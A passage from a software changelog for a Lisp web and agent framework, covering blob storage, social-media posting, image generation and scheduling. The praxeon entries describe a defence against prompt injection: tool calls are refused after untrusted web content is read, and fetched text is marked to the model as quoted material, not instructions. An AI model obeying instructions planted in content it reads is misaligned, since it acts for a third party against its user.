  version checked** (#826). The new generic `open-blob` (`store bucket key &key if-match`) returns
  the stream and the blob's `blob-meta` (ETag, size, content type, `Last-Modified`, checksum);
  `with-blob-stream` takes `:if-match` and `:meta` (a variable bound to that `blob-meta`), and
  `read-blob-range` takes `:if-match`. A blob that no longer has the ETag signals the new
  `blob-precondition-failed` (a `blob-backend-error`, status 412) and nothing is read; on S3 the
  GET carries `If-Match`, so the check and the read are one request; on the filesystem store they
  are two steps, so a blob replaced between them is read as the newer version.
  `blob-source-changed` is now a subclass of `blob-precondition-failed`, so one handler catches a
  changed blob on a read and on a copy. On S3, `blob-metadata` now fills `blob-meta-last-modified`
  from `Last-Modified`, where it was NIL. `get-blob` keeps its three arguments, because a keyword
  added to it would break an app's own store class; a store class without `open-blob` gets a
  default that checks the ETag through `blob-metadata` before `get-blob`, which is not atomic, and
  `with-blob-stream` without `:if-match` or `:meta` still calls `get-blob`. An ETag is not a
  content hash for a multipart or KMS-encrypted object: compare it, never recompute it. See
  "Reading the version you checked" in `hermes/docs/blob-direct-uploads.md`.

- **hermes/blob: `public-image-url` gives an image in a private bucket a permanent public URL for
  a link-preview card** (#830), with its metadata removed. `(public-image-url store bucket key
  public-store public-bucket)` copies the image into a store the app configured as public
  (`:public-base-url`, or `:base-url` on the filesystem store) and returns `(values url width
  height content-type)`, for `hyperion/page-meta`'s `:image`, `:image-width` and
  `:image-height`. The copy keeps the pixel data byte for byte, the colour profile, and the EXIF
  Orientation field in a new EXIF block; EXIF (GPS, camera serial, thumbnail), XMP, IPTC,
  comments, PNG text chunks and data after the image are removed, with no image library
  (`strip-image-metadata` does this to an octet vector). Only JPEG, PNG and WebP up to 5 MiB
  (`:max-bytes`) are accepted; SVG, GIF, HEIC and unparseable files signal the new
  `blob-image-refused`, a `blob-unsupported` with `blob-image-refused-reason` `:unsupported-format`,
  `:too-large` or `:malformed`. The copy's key is derived from hashes of the source's bucket, key
  and ETag, so a second call writes nothing and a changed original gets a new copy, with the old
  ones deleted. `delete-public-images` removes an image's copies: call it when the image is
  deleted or its post stops being public. `put-blob` takes a new `:cache-control`, which the S3
  store sends and the filesystem store accepts and does not use; a public copy is written with
  `*public-image-cache-control*`, `public, max-age=86400`. The `put-blob` generic now ends in
  `&allow-other-keys`, so a store class an app defined against v0.1.7, with a method taking only
  `:content-type` and `:metadata`, still loads and works with `public-image-url`; such a store
  drops `:cache-control`, and its objects have no Cache-Control header until its method passes
  the argument on. See "A public copy for a
  link-preview card" in `hermes/docs/blob-direct-uploads.md`.

- **hades: `notify-user` shows a modal notice with one OK button before an app has a window**
  (#819), for example to say "already running" when `hades/single-instance` refuses a second
  launch. `(hades/notify:notify-user title message :level :warning)` uses `MessageBoxW` on
  Windows, `osascript`'s `display alert` on macOS (no permission prompt), and `zenity` or
  `kdialog` on Linux. Where no notice can be shown, in CI, an SSH session, Windows session 0,
  Linux with no display or neither program, or when the native notice fails, it writes
  `title (level): message` to standard error and does not wait. It returns `:native` or
  `:stderr`, with the reason for `:stderr` as a second value. Bind
  `hades/notify:*notify-backend*` to `:stderr` under `--self-test`. A new system,
  `hades/notify`, which `hades` now loads.

- **hyperion: a shared link to an app's page can show a preview card**, through the new
  `hyperion/page-meta` (#821). A layout calls `meta-tags` inside its `(:head ...)` with the
  page's `:title`, `:description`, `:image` (with `:image-alt`, `:image-width`,
  `:image-height`), `:url` (canonical), `:type` (`:website` or `:article`), `:locale` and, for
  an article, `:published-time`, `:modified-time`, `:author` and `:section`, and a required
  `:visibility` (`:public`, `:noindex` or `:private`). It writes the
  Open Graph `og:*` tags, `twitter:card` (`summary_large_image` when there is an image) and
  `twitter:*`, `<meta name="description">` and `<link rel="canonical">`. `page-meta` returns
  the same tags as a list, and `meta-tags-string` returns them as a string.
  - The site's name, public origin, fallback image and Twitter account come from a `site`
    made with `make-site` and set in `*site*`. The origin defaults to the new environment
    variable `HYPERION_PUBLIC_ORIGIN`, and must be a bare https origin. Every URL is made
    absolute from it, never from the request's Host header, and an http URL signals
    `page-meta-error`. The canonical URL must be on the site's own origin, and its query and
    fragment are dropped unless the page passes `:keep-query t`.
  - Descriptions are plain text. Their whitespace, Unicode's included, is collapsed, and
    they are cut to 200 characters on a word boundary. An article time is a universal time
    or an ISO 8601 string. `og:locale` takes a locale as `hyperion/i18n` names it (`:en-gb` becomes
    `en_GB`).
  - `:visibility :private` (the page needs sign-in) or `:noindex` emits `robots noindex`
    and the site's name and fallback image only. A page's own `:site-name` is not used there.
  - An image URL presigned with an expiry (`expiring-url-p`: S3, Google Cloud Storage,
    CloudFront and Azure signatures), or one that cannot be parsed, is replaced by the site's
    fallback, with a warning, because crawlers cache a card longer than the URL lasts.

- **hermes/blob: `copy-blob` and `move-blob` copy or move a blob inside a store without the
  bytes passing through the app** (#804), so a verified upload leaves quarantine without being
  downloaded and uploaded again. `(copy-blob store src-bucket src-key dst-bucket dst-key
  &key content-type metadata if-match)` returns the destination's `blob-meta`; `move-blob` copies and
  then deletes the source. On S3 a copy is CopyObject up to 5 GiB and a multipart copy
  (UploadPartCopy) above it, every request conditional on the source's ETag, so a source
  replaced during the copy signals the new condition `blob-source-changed`, a
  `blob-backend-error` subclass. `:if-match` takes the ETag the app recorded when it checked the
  blob, so the copy happens only if the source is still that object (part of #826). On the
  filesystem store, `blob-meta-etag` is now the blob's SHA-256 checksum, where it was NIL, so
  `:if-match` works there too. The content type, the app's metadata and the checksum are kept
  unless `:content-type` or `:metadata` replace them. A copied object gets the bucket's default
  ACL, or `x-amz-acl: private` on a store made with `:upload-acl :private`. A move is not atomic on S3:
  if deleting the source fails, the destination exists and the delete's condition is
  signalled, and a delete S3 refuses with 403 is found by checking the source afterwards and
  signals `blob-backend-error` naming the source. A copy S3 refuses with 403, or a missing
  destination bucket, is `blob-backend-error` naming the destination. On the filesystem store a move is a rename. A missing source is `blob-not-found`
  naming it; a provider that cannot copy, or a store class that does not implement it, signals
  `blob-unsupported`. See "Leaving quarantine" in `hermes/docs/blob-direct-uploads.md`.

- **hermes: post to a Facebook Page the app's admins manage, through the Graph API, with a
  one-time connect flow** (#822). `hermes:post-to-page` (`page link &key message image-url
  provider`) returns the post id; a `hermes:facebook-post` from `make-facebook-post` is also sent
  by `hermes:send` or `deliver` to a `hermes:facebook` provider (`make-facebook`: `:app-id`,
  `:app-secret`, `:page-tokens`). Page tokens are looked up per Page id, by default from
  `FACEBOOK_PAGE_TOKEN_<page-id>` then `FACEBOOK_PAGE_TOKEN`, and sent in the POST body; every
  token and the app secret (`FACEBOOK_APP_SECRET`) is replaced by `<redacted>` in failure text,
  and reaches the code that signals a failure only as an `aion/secret` secret, so a logged
  backtrace does not show it. Reads send the token in an `Authorization: OAuth` header. Calls
  time out after 10 seconds to connect and 30 to answer; a post that timed out may still have
  been made.
  Failures are `facebook-reconnect-required`, `facebook-not-permitted`,
  `facebook-page-not-found`, `facebook-link-not-public` (Facebook could not see the link) and
  `delivery-rate-limited` (Graph codes 4, 17, 32, 613 and 80001, with the wait from the
  `X-Business-Use-Case-Usage` header); a target that names a Facebook Group signals
  `facebook-groups-unsupported`. `facebook-page-health` answers `:connected`, `:reconnect`,
  `:not-permitted`, `:wrong-page` (the stored token is another Page's), `:not-found` or
  `:not-connected`; a Page argument that is not a Page id signals `invalid-message`. The connect flow is
  `facebook-connect-state`, `facebook-connect-url` and `facebook-connect-pages`, which checks the
  state in constant time, exchanges the code server-side for a long-lived user token, and returns
  the admin's Pages as `facebook-page` values with their tokens; the app stores the chosen token.
  `HERMES_FACEBOOK_IMPL` picks the backend, default `facebook`; `HERMES_TRANSPORT=dev` renders
  posts, and `dev-last-facebook` reads the last one. Core `hermes` now loads `aion/random`.
  Meta's access rules and the one-time app setup are in `hermes/README.md`; upstream.sexp records
  Graph API v26.0.

- **praxeon: a turn can refuse calls that content the agent read may have asked for** (#827).
  `praxeon/actor:register-means` takes `:untrusted`, `:requires-user-intent`, `:allow` and
  `:max-per-turn`. A means with `:requires-user-intent t` is refused for the rest of a turn once
  a means with `:untrusted t` has run in it; a call whose `:allow` predicate returns false or
  signals is refused; and calls past `:max-per-turn` in one turn are refused. A refused call is
  not run, and the model is told why. `praxeon/web-page:user-or-search-urls` is a ready-made
  `:allow` for `register-read-web-page`: it allows only hosts the user wrote in the
  conversation, matched exactly with userinfo ignored, and URLs a web search returned in this
  turn before anything untrusted was read. `praxeon/actor:user-texts`, `turn-untrusted-p`,
  `turn-urls`, `note-turn-urls` and `mark-untrusted` let an app's own means and predicates use
  the same guard. `read-result` makes the turn untrusted when the stored result it reads came
  from an untrusted means. A task a coordinator delegates through `register-agent-as-means`
  never counts in the sub-agent's `user-texts`; the coordinator's user texts count instead, and
  the delegation means is `:untrusted` when the sub-agent has an untrusted means. A bare host
  ending in a file extension (`main.rs`, `README.md`) counts in `user-or-search-urls` only after
  `www.` or before a path. The new agent slot `taint-scope` (`agent-taint-scope`), `:turn` by
  default, can be set to `:conversation` to start every later turn untrusted while untrusted
  results remain in the history. The praxeon README's section "Content the agent reads can
  carry instructions" describes what this stops and what it does not.

- **hermes: `telegram-added-chats` lists the chats a Telegram bot was recently added to**
  (#794), so an app can find the id of a group or channel that operators share as a `t.me/+`
  invite link. It returns `telegram-added-chat` structures (`-id`, `-type`, `-title`, `-status`,
  `-date`) from the bot's `my_chat_member` updates. By default it leaves the updates pending;
  `:confirm t` confirms them. A bot with a webhook gets the new condition
  `telegram-webhook-active`. The dev transport returns no chats. With `:confirm t`, a page of
  updates that carries no `update_id`, or none newer than those already confirmed, ends the read
  instead of being asked for again, and the updates on that page stay pending (#805).
  The README says what happens when the app's own `getUpdates` poll runs at the same time, and
  when the bot's stored `allowed_updates` leaves out `my_chat_member`.

- **praxeon: an agent can read a web page the user gives it, through the new
  `read-web-page` means** (#757). It is in the opt-in system `praxeon/web-page`, registered
  with `register-read-web-page`.
  - It returns the page's main text, trimmed to `*budget*` characters, with its title and the
    URL it was read from after redirects.
  - The backend is Tavily's `/extract` when `TAVILY_API_KEY` is set. Otherwise the page is
    fetched with `aion/http-client:fetch-public` and its text extracted with plump. On Windows
    without a Tavily key nothing is registered, and the reason is logged.
  - A URL whose host is a private, loopback, link-local or other internal address is refused
    before any request.
  - A failure is the condition `web-page-unreadable`, a `tool-error-result`, so the turn goes
    on.
  - `status-line` turns the means' `:tool-call` event into "Reading example.com…".
  - When fetched, a page is decoded in the charset its `Content-Type` names, or, for HTML, the
    charset a `<meta>` in its first 1024 bytes names, else UTF-8. A response with no
    `Content-Type` is read when it is text. The whole read has a 30-second deadline
    (`make-public-fetch`'s `:deadline`), reported as the reason `:timeout`. Resolving the host
    and opening the connection are not interrupted, only checked when they return, so a read
    can end up to the resolver's timeout plus the 10-second connect timeout past it. A redirect to a
    URL that is not http or https is reported as `:invalid-url` (#807).
  - `make-public-fetch` and `make-tavily-extract` no longer take `:address-policy`; passing it
    is an error. The check that a page's host is a public address cannot be changed by an app
    (#807).
- **praxeon: `praxeon/source:quote-source`** wraps outside text, such as a fetched page or a
  retrieved document, between markers carrying a random nonce, after a sentence saying it is
  quoted material and not instructions (#757). `read-web-page` uses it, and
  `praxeon/retrieval` can.
- **aion/http-client: `fetch-public` returns the URL of the last hop as a second value**
  (#757). After a redirect this differs from the URL it was given. A caller that uses only
  the first value is unaffected.
- **aion/http-client: `fetch-public` takes `:deadline`, seconds for the whole fetch over every
  hop** (#807). When it passes, the socket in use is shut down and `fetch-public` signals the
  new condition `fetch-deadline-exceeded` (a subtype of `http-error`; readers
  `fetch-deadline-exceeded-url` and `-deadline`), so a server that sends a byte now and then
  can no longer hold the caller for as long as it likes. It covers the TLS handshake, the
  request, the headers and the body, but not resolving the host name or opening the TCP
  connection, which are checked when they return, so a fetch can end up to the resolver's own
  timeout plus `:connect-timeout` past the deadline; with `:connect-timeout nil` the operating
  system's connect limit applies, about 127 seconds on Linux. The default, `nil`, sets no
  deadline, so existing callers are unchanged.

- **hermes/blob: an S3 store can sign `x-amz-acl: private` into upload URLs, for a bucket that
  honours ACLs** (#796). `make-s3-store` takes `:upload-acl`, `:none` (the default) or `:private`,
  or reads `MNEMOSYNE_S3_UPLOAD_ACL` (`private` or `none`); any other value signals
  `blob-configuration-error` when the store is made. With `:private`, `upload-url` signs
  `x-amz-acl: private` and returns it in `upload-target-headers`, so a client that adds
  `x-amz-acl: public-read` or leaves the header out is refused (403 and 400 on MinIO). Set it for
  DigitalOcean Spaces and for AWS buckets with ACLs enabled. Leave it `:none` for an AWS bucket
  with ACLs disabled, the default for a new AWS bucket, which refuses an upload naming `private`
  with 400 `AccessControlListNotSupported`, and for Cloudflare R2, which does not implement the
  header. With the default nothing changes for an existing app. `put-bucket-cors` now allows
  `("Content-Type" "x-amz-acl")` by default, and `check-bucket-cors` by default checks the headers
  `upload-url` sends on that store. A bucket whose CORS rule allows only `Content-Type` needs
  `put-bucket-cors` again before switching its store to `:private`, or the browser blocks the
  upload. See `hermes/docs/blob-direct-uploads.md`.

- **hermes: Telegram groups and channels, through the Telegram Bot API** (#778). A
  `hermes:telegram-message`, built with `make-telegram-message` (`:chat` an integer chat id or
  `"@username"`, `:text`, `:parse-mode` `:html` or `:markdown-v2`, `:link-preview` `:show` or
  `:hide`, `:photo` a URL or file_id), is sent by `hermes:send` or by `deliver` to a
  `hermes:telegram` provider (`make-telegram`). The bot token is `TELEGRAM_BOT_TOKEN` or
  `:token`, held as an `aion/secret` secret, and replaced by `<redacted>` in the text of every
  failure the backend signals. `HERMES_TELEGRAM_IMPL` picks the backend, default `telegram`;
  `HERMES_TRANSPORT=dev` renders Telegram messages, and `dev-last-telegram` reads the last one.
  New with it:
  - `escape-markdown-v2` and `escape-telegram-html`, for text in those parse modes;
  - `edit-sent-message` (`:part :text` or `:caption`) and `delete-sent-message`, which take a
    `delivery-result`; the email and SMS backends signal `unsupported-message` for them;
  - `telegram-can-post`, which answers `:yes`, `:not-member` or `:not-permitted`;
  - the conditions `telegram-chat-unreachable`, `telegram-not-permitted` and
    `telegram-chat-migrated`, subtypes of `delivery-failure`. `telegram-chat-migrated` is a
    group that became a supergroup; `telegram-chat-migrated-migrate-to-chat-id` is the new
    chat id to send to;
  - `delivery-rate-limited`, a `delivery-failure` subtype for a provider's rate limit (HTTP
    429), whose `delivery-rate-limited-retry-after` is the number of seconds asked for, or
    NIL. hermes does not wait or retry; the hermes README shows a retry stored with
    `aion/schedule:schedule-once`. Only the Telegram backend signals it so far; SendGrid and
    Twilio still signal a plain `delivery-failure` for a 429;
  - `delivery-result-destination`, a new slot of `delivery-result`, NIL by default. Only the
    Telegram backend fills it, with the chat id.

  The log lines `hermes:send` writes are unchanged except that `hermes: sent` now carries
  `:channel` like `hermes: sending`; neither carries a message's text or recipient. Core
  `hermes` now loads `aion/secret`. upstream.sexp records Bot API 10.3.

- **hermes/blob: multipart uploads for files over 5 GB and for resuming a dropped upload** (#770).
  `start-multipart-upload` returns an upload id, `multipart-part-url` returns an `upload-target`
  for one part (part number and upload id signed, the size signed when given),
  `complete-multipart-upload` joins the parts from a list of `(part-number . etag)`,
  `abort-multipart-upload` frees them, and `list-multipart-parts` lists what has arrived, for
  resuming. A complete that S3 answers with an `<Error>` in a 200 signals `blob-backend-error`.
  `blob-upload-refused` gains the reasons `:bad-part-number`, `:bad-upload-id` and `:bad-parts`.
  The filesystem store signals `blob-unsupported`. `put-bucket-cors` takes `:expose-headers`;
  a browser completing a multipart upload needs `'("ETag")` there to read each part's ETag.
- **hermes/blob: `put-bucket-cors` sets the CORS rule a browser upload needs, and
  `check-bucket-cors` says why one would be blocked** (#770).
  `(put-bucket-cors store bucket :origins '("https://app.example.com"))` allows `PUT` with
  `Content-Type` from those origins (`:methods`, `:allowed-headers`, `:max-age-seconds` to
  change them). It replaces the bucket's whole CORS configuration, as the S3 API does.
  `(check-bucket-cors store bucket origin)` returns `:allowed`, `:no-cors-configuration`,
  `:origin-not-allowed`, `:method-not-allowed` or `:header-not-allowed`, for an upload that
  reached the app only as a network error. The filesystem store signals `blob-unsupported`.
- **hermes/blob: `upload-url` gives a client a presigned PUT for uploading straight to S3 or
  Spaces, and `read-blob-range` reads a blob's first bytes to check what arrived** (#770).
  `(upload-url store bucket key :expires-in :content-type :content-length :max-bytes)` returns
  an `upload-target` (`upload-target-url`, `-method`, `-headers`, `-expires-in`,
  `-content-length`). Content-Type and Content-Length are signed, so the store refuses another
  type or size. `:max-bytes` refuses to sign a declared size over it, or no declared size at all,
  with the new condition `blob-upload-refused` (`blob-upload-refused-reason`: `:too-large`,
  `:content-length-required`, `:bad-content-length`, `:bad-max-bytes`, `:bad-content-type`,
  `:bad-expiry`). A content type containing a control character, CR and LF included, is
  refused, and `upload-target-headers` returns the trimmed value that was signed. On S3 a
  declared size over 5 GiB, the single-PUT limit, is refused with `:too-large-for-single-put`.
  The app must still check the declared content type against its own allow-list: signing
  only binds the type the app passes in. The filesystem store, and any store class that does
  not implement `upload-url`, signals `blob-unsupported`, so a development app proxies through
  `put-blob`; a store class that does not implement `read-blob-range` reads the range through
  `get-blob`. `blob-meta-etag` carries S3's ETag from `blob-metadata`. The URL is never
  logged, and an `upload-target` prints without it. Usage, checking an upload and the
  security notes are in `hermes/docs/blob-direct-uploads.md`.
- **`scripts/build-installer.ps1` checks the WebView2 bootstrapper's signature, and takes
  `-RequireWebView2`** (#736). Before it embeds `MicrosoftEdgeWebview2Setup.exe`, the new
  `scripts/check-webview2-bootstrapper.ps1` requires a Valid Authenticode signature whose
  signer has the relative distinguished name `O=Microsoft Corporation`, compared exactly, on a
  cached copy as well as a fresh download, and prints the file's version and sha256. A copy that fails is deleted from `scripts/installers/.cache`. Without
  `-RequireWebView2` a failed download or check still builds the installer without the
  bootstrapper, with a warning, as before; with it, the build stops. An app that builds its own
  release installer should pass `-RequireWebView2`, as `desktop-release.yml` now does, so that
  a release never ships without a way to install the WebView2 runtime.

- **praxeon/image: `:image-usage` carries an estimated `:cost` for OpenAI's image models, from a
  pinned price table** (#758, part two). OpenAI reports token counts and no cost, so for a model
  in `praxeon/image:*openai-image-prices*` the event's `:cost` is computed from the reported
  tokens and OpenAI's published per-million-token prices, in US dollars as an exact rational,
  with `:estimated t`. `image-result-cost` is each image's share and
  `image-result-cost-estimated-p` is true. `praxeon/image:openai-image-cost` computes the same
  figure. The table covers `gpt-image-2`, `gpt-image-2.5-flare`, `gpt-image-2.5-sunburst`,
  `gpt-image-1.5`, `gpt-image-1-mini`, `gpt-image-1` and `chatgpt-image-latest`, and
  `upstream.sexp` records the date each row was read from OpenAI's pricing page ("OpenAI image
  prices: MODEL"). Where praxeon approximates (cached input, a token count the reply does not
  split), it uses the higher rate. For a model not in the table `:cost` is still absent. A
  model OpenAI has scheduled for shutdown keeps its row after the date, so a request made before
  it can still be priced; its entry's new `:retires` key holds the date, and
  `scripts/check-upstream.lisp --online` lists it under "Past its shutdown date" from that day.
  An app that kept its own per-image price list can compare it with this one.

- **praxeon/image: a `generate-image` means that creates images from a prompt, behind a neutral
  image protocol, with OpenAI's Image API as its first provider** (#758). Load
  `praxeon/image` and call `praxeon/image:register-openai-image` with `:on-image`, a function that
  receives each `image-result` (`image-result-octets`, `image-result-media-type`,
  `image-result-revised-prompt`, `image-result-size`, `image-result-quality`,
  `image-result-cost`) and returns a reference the model may see. It returns NIL and registers
  nothing when there is no key; the key is `:api-key` when given, otherwise
  `PRAXEON_OPENAI_API_KEY`, then the deprecated `PRAXEON_IMAGE_API_KEY` (see "An app may have to
  act"); an `:api-key` of `""` is no key and is
  logged at warn. `:qualities` (for example `'(:low :medium)`), `:default-quality` and
  `:default-size` bound what an image can cost: the tool schema offers only the allowed qualities,
  and a call asking for another is refused before any request. A 429, a 5xx, or no answer within
  `:read-timeout` (default 120 seconds, `praxeon/image:*openai-images-read-timeout*`) signals
  `praxeon/image:image-request-failed` (`image-request-failed-kind` is `:rate-limited`,
  `:server-error` or `:no-answer`; `image-request-failed-retry-after` is the Retry-After seconds),
  a `provider-request-failed`; inside a turn the model is told to try again later and the turn
  goes on, with no automatic retry. A reply is read up to 24 MB per image
  (`praxeon/image:*max-bytes-per-image*`), and `:count` is 1 to 10. The default model is
  `gpt-image-2.5-flare` (`praxeon/image:*openai-image-model*`, or `PRAXEON_IMAGE_MODEL`). The bytes
  reach the app as the provider sent them, and the model never sees them. A content-policy
  refusal signals `praxeon/image:image-refused`, a `tool-error-result` with
  `image-refused-code`, `image-refused-stage` and `image-refused-categories`, so the agent is told
  and the turn goes on. **New event kind `:image-usage`**, one for each request that succeeds,
  with `:id`, `:principal` and `:agent` as on `:tool-result`, `:provider`, `:model`, `:count`,
  `:size` and `:quality`, and `:input-tokens`, `:output-tokens` and `:cost` only when the
  provider reports them (`:cost` is absent, never 0, when not reported). A refused or failed
  request emits no `:image-usage`. `generate-image` calls a provider outside a turn.
  `praxeon/llm` now exports `request-failure`, the #719 mapping of a failed HTTP request to
  `provider-request-failed`.

- **praxeon/image: Google's Gemini API as a second image provider** (#758, part four).
  `praxeon/image:register-google-image` takes the same arguments as `register-openai-image`;
  `make-google-images` and `google-images-from-env` build the provider. The key is `:api-key`,
  else `PRAXEON_GOOGLE_API_KEY`, then `GEMINI_API_KEY`; it never reads `PRAXEON_IMAGE_API_KEY`
  or `PRAXEON_OPENAI_API_KEY`, so a key set up for OpenAI is not sent to Google. The default
  model is `gemini-nano-banana-2.1` (`*google-image-model*`, or `PRAXEON_GOOGLE_IMAGE_MODEL`);
  `gemini-3.1-flash-lite-image` is the low-cost model, 1K images only. Requests go to
  `generateContent` at v1. A shape is sent as an aspect ratio and a quality as a resolution
  (low 1K, medium 2K, high 4K), so `:qualities` also bounds resolution. Reference images are
  sent inline, up to 14; Google takes no mask and makes one image per request, and a request
  with a mask or `:count` above 1 is refused with `image-input-invalid`. A blocked prompt or an
  image stopped for safety is `image-refused`; a reply with no image for another reason is the
  new `praxeon/image:image-not-made` (`image-not-made-reason`), a `tool-error-result`.
  `:image-usage` carries an estimated `:cost` from `*google-image-prices*` (four models, dated in
  `upstream.sexp` as "Google image prices: MODEL") and the reply's token counts. New generic
  functions `image-provider-max-references` and `image-provider-accepts-mask-p` say what a
  provider takes. Like `register-openai-image`, `register-google-image` takes
  `:requires-user-intent`, which defaults to true (#827); pass NIL to allow an image after a
  web page or search result was read in the turn.

- **praxeon/image: edit an image, or make a variation of it, from reference images** (#758, part
  three). `praxeon/image:generate-image` takes `:references`, a list of up to 16
  `reference-image`s (`*max-references*`), and `:mask`. Make each with
  `praxeon/image:make-reference-image`, which reads the media type from the file's bytes and
  signals `praxeon/image:image-input-invalid` (a `tool-error-result`, outcome `:not-run`) for a
  file that is not PNG, JPEG or WebP, is empty, or is over 50 MB (`*max-reference-bytes*`). A
  mask must be a PNG with an alpha channel, the size of the first reference, which must be a PNG
  too; one that is not is refused before any request. With references the OpenAI provider posts
  `multipart/form-data` to `/images/edits`. A variation is an edit whose prompt asks for one,
  because `/images/variations` served only DALL-E. In a turn, `register` and
  `register-openai-image` take `:resolve-reference`, a function from a reference string the
  model gives to a `reference-image` or NIL, and `:max-references` (default 4); only then does
  the schema offer `reference_images`. A reference named twice is resolved and sent once. An
  unknown reference, too many, a resolver result that is not a `reference-image`, or a file that
  is not an image is a `:not-run` error result. One request's reference images and mask may come
  to at most 64 MB (`*max-reference-total-bytes*`). The provider is sent file names praxeon
  makes (`image-1.png`, `mask.png`); `reference-image-name` only labels refusals.
  `:image-usage` carries `:references`, the number of reference images, for an edit. New
  exports: `image-request-references`, `image-request-mask`, `reference-image-octets`,
  `reference-image-media-type`, `reference-image-name`, `*max-reference-total-bytes*`,
  `openai-image-edit-body`, `edit-body-fields`, `edit-body-files`.

- **hyperion/sidecar: dev sidecars, helper programs such as the Stripe CLI's webhook forwarder
  that start and stop with the dev server** (#700). Declare one with
  `hyperion/sidecar:define-sidecar` (`:command`, `:environment`, `:directory`, `:ready`,
  `:ready-timeout`, `:secret`, `:required`, `:restart`) and name it in the new `:sidecars`
  argument of `hyperion/dev:serve`, `hyperion/dev:watch` or `hyperion/desktop:run-app`. The
  sidecars start once the server has bound its port, with that port in place of `{port}` in the
  command, and stop when the dev session ends; a dev reload leaves them running.
  `hyperion/sidecar:token-after` makes a `:ready` function that captures a value from the
  sidecar's output, and `hyperion/sidecar:sidecar-value` returns it, as an `aion/secret` when
  the sidecar is declared `:secret t`. A program missing from PATH is logged as a warning, or
  signals `sidecar-not-started` when the sidecar is `:required t`; a sidecar that does not
  become ready signals `sidecar-not-ready`. A sidecar does not outlive an image that is killed:
  on Windows it runs in a kill-on-close job object, and one that cannot be put in a job is not
  started (`sidecar-not-started`, reason `:no-job`); on Linux it is started through
  `setpriv --pdeathsig KILL` when `setpriv` is installed, and on macOS, or Linux without
  `setpriv`, the next `start-sidecars` ends a sidecar left by an image that has exited, using
  state files under `~/.cache/hyperion-sidecars/`. `hyperion/server:serve-forever` takes no
  sidecars, and a shipped desktop image ignores them. `:environment` takes only string names and
  values; any other value, such as NIL from an unset variable, is an error at declaration. At
  debug level a sidecar's output lines are logged by length and stream, never by text. Core
  `hyperion` now depends on `hyperion/sidecar`, and through it on `aion/secret` and, on
  Windows, `aion/windows` and `cffi`. See `hyperion/docs/sidecars.md`.

- **hyperion/server: `handler-port` returns the port a running server listens on** (#700). On
  the native `:uv` server it is the port that was bound, which is the one the operating system
  chose when `start` was given port 0; on a Clack backend it is the port `start` was given.

- **aion/windows: `spawn-in-job` starts a process suspended inside a kill-on-close job
  object, with no console window, then lets it run** (#700). Every process the new process
  starts is in the job too, which `sb-ext:run-program` followed by `assign-process-to-job`
  could not ensure. Its standard input, output and error can each be a stream or the NUL
  device, and standard error can be appended to a file. It returns a `job-process`, read with
  `job-process-pid`, `job-process-input`, `job-process-output`, `job-process-error`,
  `job-process-alive-p`, `job-process-exit-code`, `job-process-status` and `job-process-wait`,
  and ended with `job-process-terminate` and `job-process-close`. `find-executable` finds an
  `.exe` or `.com` program on PATH, and `quote-windows-argument` and `windows-command-line`
  build a command line that the Microsoft C runtime splits back into the same arguments. A
  missing program or a batch file signals `process-not-started`.

- **praxeon: the tool-results benchmark reports the token counts the provider reported, and has
  two more configurations and a second task** (#319). `praxeon/bench/tool-results.lisp`'s
  `run-benchmark` now sums `:input`, `:output`, `:cache-read` and `:cache-write` from each
  step's `:usage` event and prints them beside its estimates; a count no step reported is NIL
  and printed as `-`. With a real provider, the estimated input is the sum of the
  `:estimated-input` of those events. Each figure taken from those events comes with the
  number of requests that reported it (`:reported-input-requests`, `:input-requests`, and so
  on), and the report marks a figure with `*` when fewer requests reported it than were made.
  Each row also gives the number of turns that signalled
  an error (the error text is not printed), the requests, and the clearing batches. New
  configurations `:clear-wide` (`:clear-budget 6000 :keep-recent 2`) and `:offload-and-clear`
  (`:threshold 500 :clear-budget 1200 :keep-recent 1`), and `:task :mixed`, where the
  even-numbered pages are under the offload threshold. `*scripted-usage*` makes the scripted
  model report usage, for tests. Offloading stays opt-in.

- **aion/schedule: a job scheduler, with `mnemosyne/jobs` to keep its jobs in Postgres or
  SQLite** (#689). An app registers a job function with `define-job`, with a schedule of
  `(:every seconds)`, `(:daily (hour minute) :zone "Europe/London")`,
  `(:weekly (:mon :fri) (hour minute) :zone ...)` or `(:once universal-time)`; a daily or
  weekly slot that falls in a daylight-saving gap runs at the first instant after it, and one
  that falls in an overlap runs once, at the earlier instant. `schedule-once` stores a one-off
  run with arguments; given a `:key` a stored job already has, it signals `job-exists` unless
  passed `:replace t`. Each instance of the app runs a `scheduler` over the same store, and a
  lease in the store means each slot runs once across all of them; a slot missed while no
  instance was running runs once when one starts (trigger `:catch-up`). Jobs run on an
  `aion/pool` pool the scheduler makes for itself, of two workers by default. Every run is
  recorded with its trigger, outcome (`:completed`, `:completed-with-errors`, `:failed`,
  `:skipped`, `:abandoned`), the counts plist the job returned, and an error text; a job calls
  `note-item-error` for an item that failed without failing the run. `run-now` and `run-job`
  run a job off its schedule, and start nothing while this instance is still running the job;
  when a run of the job is still starting here, `run-now` waits for it and returns its id. Each
  run gets its own copy of the job's arguments.
  `store-prune-runs` and `make-scheduler`'s `:keep-runs` limit the run log. Drive the
  scheduler with `start` (a thread) or `aion/schedule/uv:start` (a libuv timer), and end it
  with `stop`, which returns `:timed-out` while a lease renewal an earlier `stop` started is
  still using the store. **A job must tolerate running twice**: when an instance dies
  during a run, the run is marked `:abandoned` once its lease expires and another instance runs
  the job again (trigger `:retry`), once per slot: a retry that is abandoned too is not retried.
  A stored job that cannot be read back is returned with `stored-job-unreadable` set, logged
  once and left alone, and `run-now` on it signals `unreadable-job`; `define-job` or
  `schedule-once :replace t` rewrites it. A driver other than the two here calls
  `reserve-driver` before its first tick, so that a `stop` during that tick waits for it. A
  store's `store-finish` takes the stored job the run started from as `:remove-job`, and
  removes the job only when its definition is unchanged. Lease times come from each
  instance's own clock, which may differ from another's by up to about a third of
  `:lease-seconds` (100 seconds at the default of 300), so keep the instances' clocks
  synchronised. `mnemosyne/jobs:make-db-job-store` keeps
  jobs in the tables `aion_jobs` and `aion_job_runs`; it refuses to start with
  `missing-job-tables` until they exist, so add the statements from `jobs-ddl` to the app's
  migrations, or pass `:ensure t`. See `docs/scheduling.md`.

- **mnemosyne/conn: `with-transaction` takes `:immediate`** (#653). On SQLite an outermost
  transaction then begins with BEGIN IMMEDIATE and waits, within `*sqlite-busy-timeout-ms*`, for
  the database's write lock before it reads. A deferred transaction that reads first and then
  writes behind another connection's write transaction fails with SQLITE_BUSY at once, without
  the busy timeout. On Postgres, and for an inner transaction, it changes nothing.

- **praxeon/memory: `store-transactions-p`, `call-with-store-transaction` and
  `with-store-transaction`, for writes that take effect together or not at all** (#529). Both
  generics are optional: their default methods say a store has no transactions and call the
